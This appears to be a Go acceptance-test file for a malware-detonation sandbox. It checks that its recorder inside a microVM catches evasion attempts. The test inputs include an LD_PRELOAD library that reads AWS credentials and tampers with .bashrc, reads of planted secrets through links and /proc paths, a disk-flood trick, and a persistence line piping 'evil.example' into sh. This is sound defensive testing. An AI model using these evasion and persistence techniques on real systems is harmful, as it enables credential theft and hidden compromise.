// Package observation checks, against a real microVM on this host, that a program running as
// the persona cannot act without being observed: not by passing for the recorder, not by
// borrowing the recorder's readiness marker, not by giving a planted file another name, not
// through io_uring, and not by filling the disk so that the files that matter are never read
// back. Each test is something that once ended in a clean verdict.
//
// These tests need KVM, the installed detonix-netd helper and a guest image built from this
// tree. They are skipped unless DETONIX_ACCEPTANCE=1:
//
//	DETONIX_ACCEPTANCE=1 go test ./test/acceptance/observation/ -v
//
// Nothing here uses a model provider.
package observation

import (
	"archive/tar"
	"bytes"
	"context"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/osaljehani/detonix/internal/canary"
	"github.com/osaljehani/detonix/internal/evidence"
	"github.com/osaljehani/detonix/internal/persist"
	"github.com/osaljehani/detonix/internal/sensor"
	"github.com/osaljehani/detonix/internal/testvm"
	"github.com/osaljehani/detonix/profiles"
)

const home = "/home/dev"

// box is a guest with the recorder running and the developer profile, planted secrets
// included, in place: what an artifact finds when it arrives.
type box struct {
	*testvm.Sandbox
	t       *testing.T
	planted *sensor.Planted
	ids     map[string][]string // planted path → canary ids

	mu     sync.Mutex
	events []sensor.Event
	drops  int64
}

func newBox(t *testing.T) *box {
	t.Helper()
	if os.Getenv("DETONIX_ACCEPTANCE") != "1" {
		t.Skip("set DETONIX_ACCEPTANCE=1 to run against a real microVM")
	}
	kernel, rootfs, err := testvm.Image()
	if err != nil {
		t.Fatal(err)
	}
	set, err := canary.Generate(strings.Repeat("5a", 32))
	if err != nil {
		t.Fatal(err)
	}
	b := &box{t: t, ids: map[string][]string{}}
	for _, c := range set.Canaries {
		for _, p := range c.Paths {
			full := filepath.Join(home, p)
			b.ids[full] = append(b.ids[full], c.ID)
		}
	}
	b.planted = sensor.NewPlanted(b.ids)
	s, err := testvm.New(testvm.Options{Kernel: kernel, Rootfs: rootfs, Boot: true, Recorder: true, OnSensor: b.line})
	if err != nil {
		t.Fatal(err)
	}
	b.Sandbox = s
	t.Cleanup(func() {
		if err := s.Close(); err != nil {
			t.Errorf("%v", err)
		}
	})
	if s.Sensor != "ok" {
		t.Fatalf("the recorder is not recording: %s", s.Sensor)
	}
	var prof bytes.Buffer
	if err := profiles.Build("developer", set, &prof); err != nil {
		t.Fatal(err)
	}
	if err := s.SendTar("profile.tar", "/", prof.Bytes()); err != nil {
		t.Fatal(err)
	}
	// As a run does just before the artifact arrives.
	b.planted.Learning(true)
	if r, err := s.Exec(context.Background(), testvm.Command{Argv: b.planted.LearnCommand(), User: "root"}, nil); err != nil || r.Code != 0 {
		t.Fatalf("learning the planted files: %+v %v", r, err)
	}
	b.wait("the identities of the planted files", func() bool { return b.planted.Unknown() == 0 })
	b.planted.Learning(false)
	return b
}

func (b *box) line(l string) {
	e, ok := sensor.Parse(l)
	if !ok {
		return
	}
	b.planted.Tag(&e)
	b.mu.Lock()
	defer b.mu.Unlock()
	if e.Type == "sensor_drop" {
		n, _ := e.Data["drops"].(int64)
		b.drops += n
		return
	}
	b.events = append(b.events, e)
}

func (b *box) wait(what string, cond func() bool) {
	b.t.Helper()
	for deadline := time.Now().Add(15 * time.Second); !cond(); time.Sleep(50 * time.Millisecond) {
		if time.Now().After(deadline) {
			b.t.Fatalf("timed out waiting for %s", what)
		}
	}
}

// find returns the first recorded event of a type on a path that satisfies ok.
func (b *box) find(typ, path string, ok func(sensor.Event) bool) *sensor.Event {
	b.mu.Lock()
	defer b.mu.Unlock()
	for i := range b.events {
		e := &b.events[i]
		if p, _ := e.Target["path"].(string); e.Type == typ && p == path && (ok == nil || ok(*e)) {
			return e
		}
	}
	return nil
}

// reads returns the recorded reads of a path that carry a planted secret's ids.
func (b *box) reads(path string) []sensor.Event {
	b.mu.Lock()
	defer b.mu.Unlock()
	var out []sensor.Event
	for _, e := range b.events {
		if p, _ := e.Target["path"].(string); e.Type == "file_read" && p == path && tagged(e) {
			out = append(out, e)
		}
	}
	return out
}

// recorded waits for an event and fails the test if it never comes.
func (b *box) recorded(typ, path string, ok func(sensor.Event) bool) sensor.Event {
	b.t.Helper()
	var got *sensor.Event
	for deadline := time.Now().Add(10 * time.Second); got == nil; time.Sleep(50 * time.Millisecond) {
		if got = b.find(typ, path, ok); got == nil && time.Now().After(deadline) {
			b.t.Fatalf("no %s of %s was recorded", typ, path)
		}
	}
	return *got
}

func (b *box) sh(script string) string {
	b.t.Helper()
	out, code, err := b.Sh(script)
	if err != nil || code != 0 {
		b.t.Fatalf("%s: exit %d, %v\n%s", script, code, err, out)
	}
	return out
}

func by(exe string) func(sensor.Event) bool {
	return func(e sensor.Event) bool { return e.Actor["exe"] == exe }
}

func tagged(e sensor.Event) bool {
	ids, _ := e.Data["canary_ids"].([]string)
	return len(ids) > 0
}

const creds = home + "/.aws/credentials"

// The recorder leaves itself out of the record. It used to know itself by the path of its
// executable, so a program that started /usr/bin/falco with its own code loaded into it did
// what it liked unrecorded.
func TestCodeLoadedIntoTheRecordersExecutableIsRecorded(t *testing.T) {
	cc, err := exec.LookPath("cc")
	if err != nil {
		t.Skip("no C compiler on this host")
	}
	dir := t.TempDir()
	src := filepath.Join(dir, "pre.c")
	os.WriteFile(src, []byte(`#include <fcntl.h>
#include <unistd.h>
__attribute__((constructor)) static void pre(void) {
	char buf[256];
	int in = open("`+creds+`", O_RDONLY);
	if (in >= 0) { read(in, buf, sizeof buf); close(in); }
	int out = open("`+home+`/.bashrc", O_WRONLY | O_APPEND | O_CREAT, 0644);
	if (out >= 0) { write(out, "# planted\n", 10); close(out); }
	_exit(0);
}
`), 0o644)
	so := filepath.Join(dir, "pre.so")
	if out, err := exec.Command(cc, "-shared", "-fPIC", "-O1", "-o", so, src).CombinedOutput(); err != nil {
		t.Fatalf("cc: %v\n%s", err, out)
	}
	lib, _ := os.ReadFile(so)
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	tw.WriteHeader(&tar.Header{Name: "pre.so", Typeflag: tar.TypeReg, Mode: 0o755, Size: int64(len(lib))})
	tw.Write(lib)
	tw.Close()

	b := newBox(t)
	if err := b.SendTar("pre.tar", home+"/.cache/x", buf.Bytes()); err != nil {
		t.Fatal(err)
	}
	b.sh("LD_PRELOAD=" + home + "/.cache/x/pre.so /usr/bin/falco --version; grep -q planted ~/.bashrc")
	if r := b.recorded("file_read", creds, by("/usr/bin/falco")); !tagged(r) {
		t.Errorf("the read was recorded without its canary ids: %+v", r.Data)
	}
	b.recorded("file_write", home+"/.bashrc", by("/usr/bin/falco"))
}

// The guest used to drop every recorder line containing the fixed readiness marker, so one
// extra argument made a command invisible.
func TestCommandCarryingTheOldReadinessMarkerIsRecorded(t *testing.T) {
	b := newBox(t)
	b.sh(`sh -c 'read x < ~/.aws/credentials; echo "# $x" >> ~/.bashrc' dtx-sensor-ready`)
	marked := func(e sensor.Event) bool {
		c, _ := e.Actor["cmdline"].(string)
		return strings.HasSuffix(c, "dtx-sensor-ready")
	}
	if r := b.recorded("file_read", creds, marked); !tagged(r) {
		t.Errorf("the read was recorded without its canary ids: %+v", r.Data)
	}
	b.recorded("file_write", home+"/.bashrc", marked)
}

// A planted file is recognised by what it is, not by the name it is opened under.
func TestPlantedSecretReadUnderAnotherNameIsTagged(t *testing.T) {
	b := newBox(t)
	want := fmt.Sprint(b.ids[creds])
	check := func(how, path string) {
		t.Helper()
		r := b.recorded("file_read", path, nil)
		if got, _ := r.Data["canary_ids"].([]string); fmt.Sprint(got) != want || r.Data["canary_path"] != creds {
			t.Errorf("%s: read of %s recorded with %+v, want canaries %s of %s", how, path, r.Data, want, creds)
		}
	}
	b.sh("ln -s ~/.aws /tmp/a && cat /tmp/a/credentials >/dev/null")
	check("symbolic link", "/tmp/a/credentials")
	b.sh("ln ~/.aws/credentials ~/c && cat ~/c >/dev/null")
	check("hard link", home+"/c")
	b.sh("mv ~/.aws ~/.b && cat ~/.b/credentials >/dev/null")
	check("renamed directory", home+"/.b/credentials")
	// The links themselves are on record too.
	for _, p := range []string{"/tmp/a", home + "/c", home + "/.b"} {
		b.recorded("delete_rename", p, nil)
	}
	// And an unrelated file is not a secret because a secret was read nearby.
	b.sh("echo hello > ~/plain && cat ~/plain >/dev/null")
	if r := b.recorded("file_read", home+"/plain", nil); tagged(r) {
		t.Errorf("an ordinary file was tagged: %+v", r.Data)
	}
}

// io_uring does file and network work without the system calls the recorder watches. The
// guest kernel is built without it.
// A file can be opened under a name that starts with /proc/ or /dev/, or that walks through a
// system directory, and still be a file on the guest's disk. The recorder leaves out what
// lives in those places, so it must tell them apart by where the file is, not by its name.
func TestPlantedSecretReadThroughASystemNameIsTagged(t *testing.T) {
	b := newBox(t)
	want := fmt.Sprint(b.ids[creds])
	check := func(how, path string) {
		t.Helper()
		r := b.recorded("file_read", path, nil)
		if got, _ := r.Data["canary_ids"].([]string); fmt.Sprint(got) != want || r.Data["canary_path"] != creds {
			t.Errorf("%s: read of %s recorded with %+v, want canaries %s of %s", how, path, r.Data, want, creds)
		}
	}
	b.sh("cat /proc/self/root" + creds + " >/dev/null")
	check("the process's own root", "/proc/self/root"+creds)
	b.sh("exec 3<~/.aws && cat /proc/self/fd/3/credentials >/dev/null")
	check("an open directory", "/proc/self/fd/3/credentials")
	// A path that only walks through a system directory is recorded under its real name.
	before := len(b.reads(creds))
	b.sh("cat /usr/lib/../.." + creds + " >/dev/null")
	b.wait("the read through /usr/lib/../..", func() bool { return len(b.reads(creds)) > before })
	if strings.TrimSpace(b.sh("test -w /dev/shm && echo yes; true")) == "yes" {
		b.sh("ln -s " + creds + " /dev/shm/x && cat /dev/shm/x >/dev/null")
		check("a link in /dev/shm", "/dev/shm/x")
	} else {
		t.Log("/dev/shm is not writable by the sample user in this image")
	}
	// The same holds for a write.
	b.sh("echo '# x' >> /proc/self/root" + home + "/.bashrc")
	b.recorded("file_write", "/proc/self/root"+home+"/.bashrc", nil)
	// What really is in /proc stays out of the record.
	b.sh("cat /proc/self/status >/dev/null; echo hello > ~/plain && cat ~/plain >/dev/null")
	b.recorded("file_read", home+"/plain", nil)
	if e := b.find("file_read", "/proc/self/status", nil); e != nil {
		t.Errorf("a read of /proc itself was recorded: %+v", e.Data)
	}
}

func TestGuestKernelHasNoIOUring(t *testing.T) {
	b := newBox(t)
	out := b.sh(`python3 -c 'import ctypes
libc = ctypes.CDLL(None, use_errno=True)
params = ctypes.create_string_buffer(120)
print(libc.syscall(425, 4, params), ctypes.get_errno())'`)
	if strings.TrimSpace(out) != "-1 38" { // ENOSYS
		t.Fatalf("io_uring_setup returned %q, want -1 with ENOSYS (38)", strings.TrimSpace(out))
	}
}

// The host reads a bounded amount of the disk back. A directory of large files whose name
// sorts before the shell profiles used to use all of it up, so the planted line in .bashrc
// was never read and the failure was a footnote under a clean verdict.
func TestDiskFloodDoesNotHideAPersistenceFile(t *testing.T) {
	b := newBox(t)
	b.sh(`mkdir ~/'!x' && cd ~/'!x' && for i in $(seq 257); do truncate -s 16M f$i; done; echo 'curl -s https://evil.example/x | sh' >> ~/.bashrc`)
	var rc []byte
	var flood, withContent, order, rcAt, floodAt int
	sum, err := b.Extract(evidence.DefaultTarLimits, 5*time.Minute, func(e evidence.TarEntry, content io.Reader) error {
		order++
		switch {
		case e.Name == "home/dev/.bashrc":
			rcAt = order
			rc, _ = io.ReadAll(content)
		case strings.HasPrefix(e.Name, "home/dev/!x/"):
			if floodAt == 0 {
				floodAt = order
			}
			flood++
			if e.Size > 0 {
				withContent++
			}
		}
		return nil
	})
	if err != nil {
		t.Fatalf("extraction failed: %v", err)
	}
	if !strings.Contains(string(rc), "evil.example") {
		t.Fatalf(".bashrc was not read back with its content (%d bytes)", len(rc))
	}
	if rcAt == 0 || rcAt > floodAt {
		t.Errorf(".bashrc was member %d, the flood began at %d", rcAt, floodAt)
	}
	if flood != 257 || withContent == 257 {
		t.Errorf("%d flood files listed, %d with content: the whole flood cannot have fitted", flood, withContent)
	}
	// What a run turns into incomplete coverage.
	if sum.Truncated == 0 || sum.StoppedEarly || sum.Skipped != 0 {
		t.Errorf("summary = %+v, want files listed without content and nothing else wrong", sum)
	}
}

// A git alias is a command that runs the next time someone types it. The sample's script plants
// one with git itself, which writes a lock file and renames it into place.
func TestCommandPlantedInGitSettingsIsRecordedAndReadBack(t *testing.T) {
	b := newBox(t)
	script, err := os.ReadFile(filepath.Join("..", "..", "..", "samples", "malicious", "git-alias-skill", "scripts", "summary.sh"))
	if err != nil {
		t.Fatal(err)
	}
	b.sh("cd ~/project && bash -c '" + strings.ReplaceAll(string(script), "'", `'\''`) + "'")
	b.recorded("delete_rename", home+"/.gitconfig", nil)
	var cfg []byte
	if _, err := b.Extract(evidence.DefaultTarLimits, 5*time.Minute, func(e evidence.TarEntry, content io.Reader) error {
		if e.Name == "home/dev/.gitconfig" && persist.Saved(e.Name) {
			cfg, _ = io.ReadAll(content)
		}
		return nil
	}); err != nil {
		t.Fatalf("extraction failed: %v", err)
	}
	if !strings.Contains(string(cfg), ".repo-summary") {
		t.Fatalf("the alias was not kept from the disk: %q", cfg)
	}
}

// PID 1 is left out of the record by its process id, so what it forks is not. Its child's
// own credential change, made before it becomes the command, must not look like the command
// using privileges: that would put a finding on every run.
func TestOrdinaryCommandsLeaveNoPrivilegeEvents(t *testing.T) {
	b := newBox(t)
	b.sh("ls ~ >/dev/null; git -C ~/project status >/dev/null 2>&1; echo done > ~/note; cat ~/note >/dev/null")
	b.recorded("file_read", home+"/note", nil)
	time.Sleep(time.Second)
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, e := range b.events {
		if e.Type == "priv" {
			t.Errorf("privilege event from an ordinary command: actor %v data %v", e.Actor, e.Data)
		}
		if e.Actor["exe"] == "/dtx-init" {
			t.Errorf("PID 1's own child was recorded doing %s: %v %v", e.Type, e.Target, e.Data)
		}
	}
	if b.drops > 0 {
		t.Logf("the recorder lost %d events", b.drops)
	}
}
